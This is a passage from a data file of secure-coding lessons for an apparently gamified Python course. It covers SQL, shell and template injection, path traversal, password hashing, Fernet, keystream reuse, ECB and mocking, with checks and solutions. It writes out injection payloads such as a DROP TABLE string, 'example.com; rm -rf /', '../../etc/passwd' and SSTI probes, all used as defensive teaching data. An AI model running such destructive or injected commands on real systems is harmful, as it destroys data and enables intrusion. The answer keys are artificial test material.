      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `Return the query and its parameters separately: <code>("SELECT ... WHERE name = ?", (name,))</code> — the value never touches the SQL string.`,
    task: `Write <code>build_query(name)</code> returning a <code>(sql, params)</code> tuple that looks up a user by name using a <code>?</code> placeholder — the raw name must NOT appear in <code>sql</code>. Call it with the malicious <code>evil</code> value and capture <code>sql, params</code>.`,
    starter: `evil = "x'; DROP TABLE users;--"\n\n# def build_query(name): return (sql_with_placeholder, params_tuple)\n# sql, params = build_query(evil)\n`,
    check: `
if 'sql' not in globals() or 'params' not in globals():
    _feedback = "Create sql and params via build_query."
elif "?" in sql and "DROP TABLE" not in sql.upper() and "SELECT" in sql.upper() and params == (evil,):
    _passed = True; _feedback = "🛡️ The injection payload stayed in params as plain data — the query's meaning is fixed. That's parameterization."
else:
    _feedback = f"sql must use a ? placeholder (no raw value) and params must be (name,). Got sql={globals().get('sql')!r}, params={globals().get('params')!r}."
`,
    hints: ["Return the SQL with a ? where the value goes.", "Put the actual name in the params tuple: (name,).", "The raw name must never be concatenated into the SQL string."],
    solution: `evil = "x'; DROP TABLE users;--"\n\ndef build_query(name):\n    return ("SELECT * FROM users WHERE name = ?", (name,))\n\nsql, params = build_query(evil)\nprint(sql, params)`,
  },
  {
    id: "s5", world: "w23", title: "Don't Shell-Inject", xp: 120,
    story: `Running external commands is fine — building them from user input with a shell is not.`,
    deepDive: `<code>subprocess.run(cmd, shell=True)</code> with interpolated input lets <code>;</code>, <code>|</code>, <code>&&</code> and backticks run extra commands. The fix: pass an <b>argument list</b> and let <code>shell</code> stay False (the default), so the OS executes exactly one program with those literal args:
<pre>import subprocess
subprocess.run(["nmap", "-sV", target])     # safe: target is one argument
# subprocess.run(f"nmap -sV {target}", shell=True)   # injectable</pre>
<p>With a list, <code>example.com; rm -rf /</code> is a single (nonsensical) hostname argument — the shell never sees the metacharacters.</p>`,
    why: `"How do you safely shell out?" → argument list, shell=False. Seeing shell=True with f-strings in a review is a classic command-injection finding.`,
    keyPoints: [
      "Pass a list of args; leave shell=False (default).",
      "shell=True + interpolated input = command injection.",
      "Validate/allowlist inputs on top for defense in depth.",
    ],
    references: [
      { title: "Python docs — subprocess security", url: "https://docs.python.org/3/library/subprocess.html#security-considerations" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `Build the command as a list: <code>["nmap", "-sV", target]</code> — never one shell string.`,
    task: `Write <code>scan_cmd(target)</code> that returns the argument <b>list</b> to run <code>nmap -sV &lt;target&gt;</code>. Call it with the malicious <code>evil</code> value; the result must be a 3-element list with <code>evil</code> as a single argument.`,
    starter: `evil = "example.com; rm -rf /"\n\n# def scan_cmd(target): return [...]  (a list, never a shell string)\n# args = scan_cmd(evil)\n`,
    check: `
if 'args' not in globals():
    _feedback = "Create args via scan_cmd."
elif isinstance(args, list) and args == ["nmap", "-sV", evil] and len(args) == 3:
    _passed = True; _feedback = "💣→🧯 The injection payload is one inert argument, not shell syntax. shell=False by construction."
else:
    _feedback = f"Expected ['nmap', '-sV', target] as a list. Got {globals().get('args')!r}."
`,
    hints: ["Return [\"nmap\", \"-sV\", target] — a list.", "Do not build one big string, and never use shell=True.", "The malicious value should sit as a single list element."],
    solution: `evil = "example.com; rm -rf /"\n\ndef scan_cmd(target):\n    return ["nmap", "-sV", target]\n\nargs = scan_cmd(evil)\nprint(args)`,
  },
  {
    id: "s6", world: "w23", title: "Stop Path Traversal", xp: 130,
    story: `A user-supplied filename like <code>../../etc/passwd</code> must never let them read outside your directory.`,
    deepDive: `Join the user name to your base, <b>normalise</b>, then confirm the result is still inside the base before using it:
<pre>import os
base = os.path.normpath(base)
full = os.path.normpath(os.path.join(base, name))
if full == base or full.startswith(base + os.sep):
    return full          # safe
return None              # traversal attempt</pre>
<p>Normalising collapses the <code>..</code> segments so you can test containment. Reject anything that escapes.</p>`,
    why: `Path traversal / directory escape is a common finding in file-serving and upload code. The normalise-then-contain check is the expected fix.`,
    keyPoints: [
      "Normalise the joined path, then verify it stays under the base.",
      "Reject results that resolve outside the base (../ escapes).",
      "Don't trust the filename — contain it.",
    ],
    references: [
      { title: "OWASP — Path Traversal", url: "https://owasp.org/www-community/attacks/Path_Traversal" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `<pre>full = os.path.normpath(os.path.join(base, name))
inside = full == base or full.startswith(base + os.sep)</pre>`,
    task: `Write <code>safe_join(base, name)</code> that returns the normalised path if it stays inside <code>base</code>, else <code>None</code>. Set <code>ok</code> = <code>safe_join("/srv/data", "report.txt")</code> and <code>escape</code> = <code>safe_join("/srv/data", "../../etc/passwd")</code>.`,
    starter: `import os\n\n# def safe_join(base, name): ...  return path if inside base else None\n# ok = ? ; escape = ?\n`,
    check: `
if 'ok' not in globals() or 'escape' not in globals():
    _feedback = "Create ok and escape via safe_join."
elif ok == "/srv/data/report.txt" and escape is None:
    _passed = True; _feedback = "🛡️ Normalised and contained — the ../ escape resolved to /etc/passwd and was rejected."
else:
    _feedback = f"Expected ok '/srv/data/report.txt' and escape None. Got ok={globals().get('ok')!r}, escape={globals().get('escape')!r}."
`,
    hints: ["normpath(join(base, name)) collapses the .. segments.", "Keep it only if it equals base or starts with base + os.sep.", "Return None when it escapes."],
    solution: `import os\n\ndef safe_join(base, name):\n    base = os.path.normpath(base)\n    full = os.path.normpath(os.path.join(base, name))\n    if full == base or full.startswith(base + os.sep):\n        return full\n    return None\n\nok = safe_join("/srv/data", "report.txt")\nescape = safe_join("/srv/data", "../../etc/passwd")\nprint(ok, escape)`,
  },
  {
    id: "s8", world: "w23", title: "Password Hashing (real PBKDF2)", xp: 140, requires: ["cryptography"],
    story: `Now the real thing: hash a password with a slow, salted key-derivation function using the <code>cryptography</code> library — loaded live into your browser.`,
    deepDive: `Never store passwords as plaintext or a single fast hash (SHA-256) — GPUs brute-force those billions/sec. Use a deliberately slow, salted KDF so each guess is expensive:
<pre>from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.hazmat.primitives import hashes
kdf = PBKDF2HMAC(algorithm=hashes.SHA256(), length=32, salt=salt, iterations=100_000)
digest = kdf.derive(password_bytes)          # store salt + digest
PBKDF2HMAC(...).verify(password_bytes, digest)  # raises on mismatch</pre>
<p>Each PBKDF2HMAC object is single-use — build a fresh one to derive and another to verify. In production prefer <b>argon2</b> or <b>bcrypt</b> (memory-hard); PBKDF2 is the stdlib-adjacent baseline.</p>
<p>The environment fetches the real <code>cryptography</code> wheel from the CDN the first time you Run — the same library you'd <code>pip install</code> locally.</p>`,
    why: `"How do you store passwords?" has one acceptable shape: slow, salted KDF (argon2/bcrypt/PBKDF2) with per-user salt — never plain or SHA-only. Running it cements it.`,
    keyPoints: [
      "Slow + salted KDF per password; store salt + digest, never the password.",
      "PBKDF2HMAC.derive() to hash; .verify() to check (raises on mismatch).",
      "Prefer argon2/bcrypt in prod; never a bare fast hash.",
    ],
    references: [
      { title: "cryptography — PBKDF2HMAC", url: "https://cryptography.io/en/latest/hazmat/primitives/key-derivation-functions/#pbkdf2" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `<pre>kdf = PBKDF2HMAC(algorithm=hashes.SHA256(), length=32, salt=salt, iterations=100000)
digest = kdf.derive(password)</pre>`,
    task: `Derive <code>digest</code> (hex) from <code>password</code> with PBKDF2HMAC-SHA256 (length 32, 100000 iterations, the given <code>salt</code>). Then set <code>matches</code> True if verifying the same password succeeds, and <code>rejects</code> True if a wrong password is refused.`,
    starter: `from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC\nfrom cryptography.hazmat.primitives import hashes\n\npassword = b"correct horse battery staple"\nsalt = b"per-user-salt-16"\n\n# digest = ? (hex) ; matches = ? ; rejects = ?\n`,
    check: `
if 'digest' not in globals() or 'matches' not in globals() or 'rejects' not in globals():
    _feedback = "Create digest, matches and rejects."
elif isinstance(digest, str) and len(digest) == 64 and matches is True and rejects is True:
    _passed = True; _feedback = "🔑 Real PBKDF2: salted, 100k iterations, verifies the right password and refuses the wrong one."
else:
    _feedback = f"Expected a 64-hex digest, matches True, rejects True. Got digest len {len(str(globals().get('digest','')))}, matches={globals().get('matches')!r}, rejects={globals().get('rejects')!r}."
`,
    hints: ["Build a fresh PBKDF2HMAC each time (they're single-use): one to derive, one to verify.", "digest = kdf.derive(password).hex().", "Use a new kdf.verify(password, bytes.fromhex(digest)) in try/except; wrong password raises."],
    solution: `from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC\nfrom cryptography.hazmat.primitives import hashes\n\npassword = b"correct horse battery staple"\nsalt = b"per-user-salt-16"\n\ndef kdf():\n    return PBKDF2HMAC(algorithm=hashes.SHA256(), length=32, salt=salt, iterations=100000)\n\ndigest = kdf().derive(password).hex()\n\nmatches = False\ntry:\n    kdf().verify(password, bytes.fromhex(digest)); matches = True\nexcept Exception:\n    matches = False\n\nrejects = False\ntry:\n    kdf().verify(b"wrong password", bytes.fromhex(digest))\nexcept Exception:\n    rejects = True\nprint(digest, matches, rejects)`,
  },
  {
    id: "s9", world: "w23", title: "Parameterized SQL on a Real DB", xp: 140, requires: ["sqlite3"],
    story: `You learned the pattern — now prove it. Spin up a real SQLite database and watch a parameterized query neutralize an injection payload.`,
    deepDive: `A live <code>sqlite3</code> database (loaded into your browser) makes the point concrete. The same payload that would wreck a string-built query is inert when bound as a parameter:
<pre>con = sqlite3.connect(":memory:")
con.execute("INSERT INTO users VALUES (?)", (name,))            # bound = data
con.execute("SELECT name FROM users WHERE name = ?", (evil,))   # DROP never runs</pre>
<p>Because the value travels separately from the SQL text, <code>"alice'; DROP TABLE users;--"</code> is just a (non-matching) name. The table survives.</p>`,
    why: `Demonstrating injection safety against a real DB — not just describing it — is the difference between knowing the term and knowing the fix.`,
    keyPoints: [
      "Placeholders bind values as data; the SQL text is fixed.",
      "An injection payload becomes a harmless literal — the table is untouched.",
      "This is exactly what ORMs do under the hood.",
    ],
    references: [
      { title: "Python docs — sqlite3 placeholders", url: "https://docs.python.org/3/library/sqlite3.html#how-to-use-placeholders-to-bind-values-in-sql-queries" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `<pre>con.execute("SELECT name FROM users WHERE name = ?", (evil,))
# table still intact afterwards</pre>`,
    task: `A real in-memory DB is yours to build. Create a <code>users</code> table with <code>alice</code> and <code>bob</code>. Do a parameterized lookup for the malicious <code>evil</code> value, then set <code>found</code> = rows for name <code>"alice"</code> and <code>table_intact</code> = True if the table still holds 2 rows.`,
    starter: `import sqlite3\nevil = "alice'; DROP TABLE users;--"\n\n# con = sqlite3.connect(":memory:"); create users(name) with alice, bob\n# do a parameterized lookup with evil, then set found and table_intact\n`,
    check: `
if 'found' not in globals() or 'table_intact' not in globals():
    _feedback = "Create found and table_intact."
elif len(found) == 1 and found[0][0] == "alice" and table_intact is True:
    _passed = True; _feedback = "🛡️ The DROP payload was bound as data — the table survived and the real lookup worked. Parameterization, proven."
else:
    _feedback = f"Expected found == [('alice',)] and table_intact True. Got found={globals().get('found')!r}, table_intact={globals().get('table_intact')!r}."
`,
    hints: ["con.execute('CREATE TABLE users (name TEXT)'); con.executemany('INSERT INTO users VALUES (?)', [('alice',), ('bob',)]).", "Look up with a ? placeholder: con.execute('SELECT name FROM users WHERE name = ?', (evil,)).fetchall().", "found = lookup for 'alice'; table_intact = COUNT(*) == 2."],
    solution: `import sqlite3\nevil = "alice'; DROP TABLE users;--"\n\ncon = sqlite3.connect(":memory:")\ncon.execute("CREATE TABLE users (name TEXT)")\ncon.executemany("INSERT INTO users VALUES (?)", [("alice",), ("bob",)])\n\ncon.execute("SELECT name FROM users WHERE name = ?", (evil,)).fetchall()\nfound = con.execute("SELECT name FROM users WHERE name = ?", ("alice",)).fetchall()\ntable_intact = con.execute("SELECT COUNT(*) FROM users").fetchone()[0] == 2\nprint(found, table_intact)`,
  },
  {
    id: "s10", world: "w23", title: "Encrypt Data at Rest (Fernet)", xp: 150, requires: ["cryptography"],
    story: `Secrets you must store (tokens, config values) should be encrypted. Fernet gives you safe, authenticated symmetric encryption in a few lines.`,
    deepDive: `<code>Fernet</code> (from <code>cryptography</code>) is authenticated symmetric encryption (AES-CBC + HMAC) with a simple API — so you don't roll your own crypto:
<pre>from cryptography.fernet import Fernet
key = Fernet.generate_key()          # store this in a KMS/vault, NOT in code
f = Fernet(key)
token = f.encrypt(b"secret")         # ciphertext (tamper-evident)
f.decrypt(token)                     # -> b"secret"; wrong key / tampering raises</pre>
<p>The hard part isn't the encryption — it's <b>key management</b>: keep keys in a KMS or secrets manager, rotate them, and never commit them. Decryption with the wrong key fails loudly (authenticated).</p>`,
    why: `"How would you store a sensitive value at rest?" → authenticated symmetric encryption (Fernet/AES-GCM) with managed keys, not a hand-rolled XOR. And the honest follow-up: key management is the real problem.`,
    keyPoints: [
      "Fernet = authenticated symmetric encryption; don't roll your own.",
      "Wrong key or tampered ciphertext fails to decrypt (authenticated).",
      "Key management (KMS/vault, rotation, never in code) is the hard part.",
    ],
    references: [
      { title: "cryptography — Fernet", url: "https://cryptography.io/en/latest/fernet/" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `<pre>f = Fernet(Fernet.generate_key())
token = f.encrypt(b"secret"); f.decrypt(token)  # round-trips</pre>`,
    task: `Generate a key, encrypt <code>b"api-key-12345"</code> into <code>token</code>, and decrypt it back into <code>decrypted</code> (a str). Then confirm a <b>different</b> key can't read it: set <code>tamper_blocked</code> True if decrypting <code>token</code> with another key raises.`,
    starter: `from cryptography.fernet import Fernet, InvalidToken\n\n# token = ? ; decrypted = ? (str) ; tamper_blocked = ?\n`,
    check: `
if 'decrypted' not in globals() or 'token' not in globals() or 'tamper_blocked' not in globals():
    _feedback = "Create token, decrypted and tamper_blocked."
elif decrypted == "api-key-12345" and token != b"api-key-12345" and tamper_blocked is True:
    _passed = True; _feedback = "🔒 Encrypted, round-tripped, and a foreign key was rejected — authenticated symmetric encryption, done right."
else:
    _feedback = f"Expected decrypted 'api-key-12345', a real ciphertext token, and tamper_blocked True. Got decrypted={globals().get('decrypted')!r}, tamper_blocked={globals().get('tamper_blocked')!r}."
`,
    hints: ["key = Fernet.generate_key(); f = Fernet(key); token = f.encrypt(b'api-key-12345').", "decrypted = f.decrypt(token).decode().", "Make a second Fernet(Fernet.generate_key()); its .decrypt(token) raises InvalidToken — catch it to set tamper_blocked."],
    solution: `from cryptography.fernet import Fernet, InvalidToken\n\nkey = Fernet.generate_key()\nf = Fernet(key)\ntoken = f.encrypt(b"api-key-12345")\ndecrypted = f.decrypt(token).decode()\n\ntamper_blocked = False\ntry:\n    Fernet(Fernet.generate_key()).decrypt(token)\nexcept InvalidToken:\n    tamper_blocked = True\nprint(decrypted, tamper_blocked)`,
  },
  {
    id: "s13", world: "w23", title: "Server-Side Template Injection", xp: 140,
    story: `Build a page by dropping user input into a template string and the engine will EVALUATE that input: <code>{{7*7}}</code> becomes 49, and from there an attacker reaches server code execution. It's the bug behind the web-exploit lab's SSTI flag.`,
    deepDive: `Rendering a template from a string that <i>contains</i> user input lets the user inject template syntax, which runs on the server:
<pre>from flask import render_template_string
# VULNERABLE: user data becomes part of the template program
render_template_string("Hello " + name)        # name="{{7*7}}"   -> "Hello 49"
                                                 # name="{{config}}" -> dumps secrets -> RCE

# SAFE: the template is a constant; user data is passed as a VALUE (auto-escaped)
render_template_string("Hello {{ name }}", name=name)   # name shown literally</pre>
<p>Same root cause as SQL/command injection: never let untrusted input become <i>code</i>. Keep the template constant and pass user data as context variables, or don't server-render user input at all.</p>`,
    why: `"How is SSTI different from XSS?" — SSTI executes on the SERVER (template engine) and escalates to RCE; XSS runs in the victim's browser. Spotting a string-concatenated template is the tell.`,
    keyPoints: [
      "SSTI = user input rendered AS a template -> server-side code execution.",
      "{{7*7}} -> 49 is the classic confirmation probe.",
      "Fix: constant template + data as context vars; never concatenate input into the template.",
    ],
    references: [
      { title: "PortSwigger — Server-side template injection", url: "https://portswigger.net/web-security/server-side-template-injection" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `One render call concatenates user input into the template (injectable); the other passes it as a variable (safe).`,
    task: `Given <code>A = render_template_string("Hi " + name)</code> and <code>B = render_template_string("Hi {{ name }}", name=name)</code>: set <code>injectable</code> to the letter of the VULNERABLE one, and set <code>probe</code> to the input that confirms SSTI by evaluating to 49.`,
    starter: `# injectable = ?   # "A" or "B"\n# probe = ?         # the input that comes back as 49\n`,
    check: `
if 'injectable' not in globals() or 'probe' not in globals():
    _feedback = "Set injectable ('A' or 'B') and probe."
elif str(injectable).upper() == "A" and "7*7" in str(probe).replace(" ", "") and "{{" in str(probe):
    _passed = True; _feedback = "✅ Right — concatenating input into the template (A) is injectable; {{7*7}}->49 proves it; the fix is passing data as a context variable (B). Exploit it for real in labs/web-exploit."
else:
    _feedback = f"Expected injectable 'A' and a probe containing {{7*7}}. Got injectable={globals().get('injectable')!r}, probe={globals().get('probe')!r}."
`,
    hints: ["The call using string concatenation (+) lets input become template code.", "The probe is a template expression that multiplies 7 by 7."],
    solution: `injectable = "A"\nprobe = "{{7*7}}"\nprint(injectable, probe)`,
  },
  {
    id: "s11", world: "w23", title: "XOR & the Two-Time Pad", xp: 140,
    story: `A stream cipher XORs your data with a secret keystream. Reuse the same keystream for two messages and the secrecy collapses — XOR the two ciphertexts and the key cancels out. This is a real break (WEP, the Venona cables, reused nonces).`,
    deepDive: `XOR is its own inverse: <code>a ^ b ^ b == a</code>. Encrypt by XORing plaintext with a keystream: <code>c = m ^ ks</code>. Decrypt with the same key: <code>m = c ^ ks</code>.
<pre>c1 = m1 ^ ks
c2 = m2 ^ ks
c1 ^ c2 = (m1 ^ ks) ^ (m2 ^ ks) = m1 ^ m2    # the keystream CANCELS</pre>
<p>So two ciphertexts under the <b>same</b> keystream leak <code>m1 ^ m2</code> — no key needed. If you know (or guess) one plaintext, you instantly recover the other: <code>m2 = (c1 ^ c2) ^ m1</code>. The fix: never reuse a keystream/nonce — one key(stream) per message.</p>`,
    why: `"Why is nonce/keystream reuse catastrophic?" — because XOR cancels the key and exposes the plaintexts' XOR. Showing the two-ciphertext attack in three lines is a strong signal.`,
    keyPoints: [
      "XOR is self-inverse: a ^ b ^ b == a.",
      "Same keystream twice -> c1 ^ c2 == m1 ^ m2 (key cancels).",
      "Know one plaintext -> recover the other. Never reuse a keystream/nonce.",
    ],
    references: [
      { title: "Wikipedia — Stream cipher attacks (key reuse)", url: "https://en.wikipedia.org/wiki/Stream_cipher_attacks" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `<pre>c1 = xor(m1, ks); c2 = xor(m2, ks)
xor(c1, c2) == xor(m1, m2)   # keystream cancelled</pre>`,
    task: `A buggy cipher reuses <code>keystream</code> for both messages. Produce <code>c1</code> and <code>c2</code> (XOR each message with the keystream). Set <code>leak</code> True if <code>xor(c1,c2) == xor(m1,m2)</code>. Then, knowing <code>m1</code>, recover the other plaintext into <code>recovered</code> (must equal <code>m2</code>).`,
    starter: `m1 = b"attack at dawn!!"\nm2 = b"retreat at noon!"\nkeystream = bytes(range(16))   # BUG: reused for both messages\n\ndef xor(a, b):\n    return bytes(x ^ y for x, y in zip(a, b))\n\n# c1 = ? ; c2 = ? ; leak = ? ; recovered = ?\n`,
    check: `
if any(k not in globals() for k in ('c1','c2','leak','recovered')):
    _feedback = "Create c1, c2, leak and recovered."
elif leak is True and recovered == m2:
    _passed = True; _feedback = "🔓 Keystream reuse broken: XORing the two ciphertexts cancels the key, and one known plaintext reveals the other. Never reuse a keystream/nonce."
else:
    _feedback = f"Expected leak True and recovered == m2. Got leak={globals().get('leak')!r}, recovered={globals().get('recovered')!r}."
`,
    hints: ["c1 = xor(m1, keystream); c2 = xor(m2, keystream).", "leak = xor(c1, c2) == xor(m1, m2).", "recovered = xor(xor(c1, c2), m1)."],
    solution: `m1 = b"attack at dawn!!"\nm2 = b"retreat at noon!"\nkeystream = bytes(range(16))\n\ndef xor(a, b):\n    return bytes(x ^ y for x, y in zip(a, b))\n\nc1 = xor(m1, keystream)\nc2 = xor(m2, keystream)\nleak = xor(c1, c2) == xor(m1, m2)\nrecovered = xor(xor(c1, c2), m1)\nprint(leak, recovered)`,
  },
  {
    id: "s12", world: "w23", title: "Why ECB Leaks (use AEAD)", xp: 150, requires: ["cryptography"],
    story: `AES is strong, but the MODE matters. ECB encrypts each 16-byte block independently, so identical plaintext blocks become identical ciphertext blocks — structure leaks straight through (the famous "ECB penguin"). You can detect ECB just by spotting repeated blocks.`,
    deepDive: `ECB (Electronic Codebook) has no diffusion between blocks: <code>same block in -> same block out</code>. So a message with repeating 16-byte blocks produces repeating ciphertext blocks — an attacker sees the pattern and can even cut-and-paste blocks.
<pre>blocks = [ct[i:i+16] for i in range(0, len(ct), 16)]
leaking = len(blocks) != len(set(blocks))   # any duplicates?</pre>
<p>The fix is an <b>authenticated</b> mode with a unique nonce per message — AES-GCM (or Fernet, which wraps AES-CBC+HMAC). Those add diffusion and integrity, so identical plaintext blocks don't reveal themselves and tampering is caught. Rule: never ECB; prefer AEAD (AES-GCM).</p>`,
    why: `"What's wrong with AES-ECB?" — it leaks plaintext structure because identical blocks map to identical ciphertext. The answer and a 2-line detector show real crypto judgement.`,
    keyPoints: [
      "ECB encrypts each block independently -> identical blocks leak.",
      "Detect ECB by repeated 16-byte ciphertext blocks.",
      "Use AEAD (AES-GCM) with a unique nonce; never ECB.",
    ],
    references: [
      { title: "NIST SP 800-38A — block cipher modes", url: "https://csrc.nist.gov/pubs/sp/800/38/a/final" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `<pre>blocks = [ct[i:i+16] for i in range(0,len(ct),16)]
ecb = len(blocks) != len(set(blocks))   # duplicates -> ECB</pre>`,
    task: `A system encrypted <code>plaintext</code> (four identical 16-byte blocks) with AES-<b>ECB</b> into <code>ciphertext</code>. Split the ciphertext into 16-byte blocks, set <code>ecb_detected</code> True if any block repeats, and set <code>unique_blocks</code> to the number of distinct blocks.`,
    starter: `import os\nfrom cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes\n\nkey = os.urandom(16)\nplaintext = b"SENSITIVE_BLOCK_" * 4   # four identical 16-byte blocks\nenc = Cipher(algorithms.AES(key), modes.ECB()).encryptor()\nciphertext = enc.update(plaintext) + enc.finalize()\n\n# blocks = ? ; ecb_detected = ? ; unique_blocks = ?\n`,
    check: `
if 'ecb_detected' not in globals() or 'unique_blocks' not in globals():
    _feedback = "Create ecb_detected and unique_blocks."
elif ecb_detected is True and unique_blocks == 1:
    _passed = True; _feedback = "🔍 ECB exposed: four identical plaintext blocks became ONE repeated ciphertext block. Use AES-GCM (AEAD), never ECB."
else:
    _feedback = f"Expected ecb_detected True and unique_blocks 1. Got ecb_detected={globals().get('ecb_detected')!r}, unique_blocks={globals().get('unique_blocks')!r}."
`,
    hints: ["blocks = [ciphertext[i:i+16] for i in range(0, len(ciphertext), 16)].", "ecb_detected = len(blocks) != len(set(blocks)).", "unique_blocks = len(set(blocks))  # all four are identical, so 1."],
    solution: `import os\nfrom cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes\n\nkey = os.urandom(16)\nplaintext = b"SENSITIVE_BLOCK_" * 4\nenc = Cipher(algorithms.AES(key), modes.ECB()).encryptor()\nciphertext = enc.update(plaintext) + enc.finalize()\n\nblocks = [ciphertext[i:i+16] for i in range(0, len(ciphertext), 16)]\necb_detected = len(blocks) != len(set(blocks))\nunique_blocks = len(set(blocks))\nprint(ecb_detected, unique_blocks)`,
  },
  {
    id: "s7", world: "w23", title: "Capstone: Secure Ingest", xp: 200,
    story: `No hints. Build the intake for an untrusted job request, applying every secure-coding habit from this world at once.`,
    deepDive: `A realistic secure pipeline: parse untrusted input safely, validate it, contain any path, and mint an unguessable id. Reject anything that doesn't pass.`,
    why: `Chaining safe-parse + validation + traversal containment + secure randomness into one correct intake is exactly the secure-by-default design a reviewer wants to see.`,
    keyPoints: [
      "Parse untrusted input with json (never pickle/eval).",
      "Validate presence/types before trusting fields.",
      "Contain the path and mint ids with secrets.",
    ],
    references: [
      { title: "OWASP — Secure Coding Practices", url: "https://owasp.org/www-project-secure-coding-practices-quick-reference-guide/" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
      { title: "Bandit — Python security linter", url: "https://bandit.readthedocs.io/" },
      { title: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
    concept: `Parse <code>raw</code> (JSON) safely, require string <code>user</code> and <code>path</code>, safe-join <code>path</code> under <code>/srv/jobs</code>, and generate a <code>secrets</code> job id.`,
    task: `Parse <code>raw</code> safely. If it has string <code>user</code> and <code>path</code> AND the path stays under <code>/srv/jobs</code>, set <code>accepted=True</code>, <code>stored_path</code>=the contained path, and <code>job_id</code>=a 8-byte hex <code>secrets</code> token. Otherwise <code>accepted=False</code>.`,
    starter: `import json, os, secrets\nraw = '{"user": "alice", "path": "reports/nov.json"}'\n\n# Build accepted (bool), stored_path (str or None), job_id (hex str) securely.\n`,
    check: `
if 'accepted' not in globals() or 'stored_path' not in globals() or 'job_id' not in globals():
    _feedback = "Create accepted, stored_path and job_id."
elif accepted is True and stored_path == "/srv/jobs/reports/nov.json" and isinstance(job_id, str) and len(job_id) == 16 and all(c in "0123456789abcdef" for c in job_id):
    _passed = True; _feedback = "🏆 Secure intake: safe parse, validated, path contained, and an unguessable job id. Secure by default."
else:
    _feedback = f"Expected accepted True, stored_path '/srv/jobs/reports/nov.json', a 16-hex job_id. Got accepted={globals().get('accepted')!r}, stored_path={globals().get('stored_path')!r}."
`,
    hints: [],
    solution: `import json, os, secrets\nraw = '{"user": "alice", "path": "reports/nov.json"}'\n\ndef safe_join(base, name):\n    base = os.path.normpath(base)\n    full = os.path.normpath(os.path.join(base, name))\n    return full if (full == base or full.startswith(base + os.sep)) else None\n\naccepted = False\nstored_path = None\njob_id = ""\ntry:\n    data = json.loads(raw)\n    if isinstance(data.get("user"), str) and isinstance(data.get("path"), str):\n        sp = safe_join("/srv/jobs", data["path"])\n        if sp is not None:\n            stored_path = sp\n            job_id = secrets.token_hex(8)\n            accepted = True\nexcept Exception:\n    accepted = False\nprint(accepted, stored_path, job_id)`,
  },

  /* ================= WORLD 24: CODE QUALITY & TESTING ================= */
  {
    id: "t1", world: "w24", title: "Mock the Network", xp: 120,
    story: `You can't hit a real API in a unit test — it's slow, flaky, and may not exist yet. You <b>mock</b> it and test your logic in isolation.`,
    deepDive: `<code>unittest.mock</code> replaces a dependency with a stand-in you control:
<pre>from unittest.mock import Mock
client = Mock()
client.get.return_value.json.return_value = {"status": "up"}
# now client.get(anything).json() == {"status": "up"}
client.get.assert_called()        # verify it was used</pre>
<p>Use <code>Mock</code>/<code>MagicMock</code> for objects, <code>patch</code> to swap a name during a test, and <code>side_effect</code> to raise or return a sequence. The point: test <i>your</i> code, not the network.</p>`,
    why: `"How do you test a function that calls an external service?" → mock/patch the client. It's asked constantly and it's how real test suites stay fast and deterministic.`,
    keyPoints: [
      "Mock() stands in for a dependency; set return_value (chained for .get().json()).",
      "patch() swaps a name for the duration of a test; side_effect raises/sequences.",
      "assert_called_with verifies how the dependency was used.",
    ],
    references: [
      { title: "Python docs — unittest.mock", url: "https://docs.python.org/3/library/unittest.mock.html" },
      { title: "pytest documentation", url: "https://docs.pytest.org/" },
    ],
    concept: `<pre>client = Mock()
client.get.return_value.json.return_value = {"status": "up"}</pre>`,
    task: `<code>get_status(client, host)</code> (provided) calls <code>client.get(url).json()["status"]</code>. Build a <code>Mock</code> client so that <code>result = get_status(client, "h1")</code> equals <code>"up"</code> — with no real network.`,
    starter: `from unittest.mock import Mock\n\ndef get_status(client, host):\n    resp = client.get(f"https://api/{host}")\n    return resp.json()["status"]\n\n# build a Mock client, then: result = get_status(client, "h1")\n`,
    check: `
if 'result' not in globals():
    _feedback = "Create result by calling get_status with a Mock client."
elif result == "up":
    _passed = True; _feedback = "🧪 Tested in isolation — the mock stood in for the API, so the test is fast and deterministic."
else:
    _feedback = f"Expected result 'up'. Got {globals().get('result')!r}. Set client.get.return_value.json.return_value = {{'status': 'up'}}."
`,
